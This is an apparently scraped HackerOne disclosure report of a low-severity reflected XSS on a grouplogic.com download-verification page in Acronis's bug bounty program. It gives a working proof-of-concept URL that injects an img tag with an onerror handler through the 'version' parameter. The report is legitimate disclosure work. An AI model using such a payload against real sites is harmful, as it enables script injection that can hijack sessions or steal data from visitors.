---
title: "Reflected XSS on http://www.grouplogic.com/files/glidownload/verify.asp"
type: raw-vuln-report
source: hackerone
program: acronis
platform_id: "859395"
url: https://hackerone.com/reports/859395
severity: low
state: closed
published: 2021-04-13
submitted: 2020-04-25
fetched_at: 2026-11-04
immutable: true
---

# Reflected XSS on http://www.grouplogic.com/files/glidownload/verify.asp

## Report Details
- **Report ID**: 859395
- **URL**: https://hackerone.com/reports/859395
- **State**: Closed
- **Severity**: low
- **Submitted**: 2020-04-25T21:20:25.180Z
- **Disclosed**: 2021-04-13T13:23:29.831Z

## Reporter
- **Username**: ali
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: acronis

## Vulnerability Information
Hello there,
I hope you are well!

As I see, Group Logic is your subsidary and www.grouplogic.com is a managed website by Acronis.
{F803772}

I found a reflected xss on http://www.grouplogic.com/
PoC: http://www.grouplogic.com/files/glidownload/verify.asp?version=AC12%27%3E%3Cimg%20src=v%20onerror=alert(document.domain)%3E

## Impact

Reflected XSS

Best Regards,
@mygf

## Attachments
- 1.png
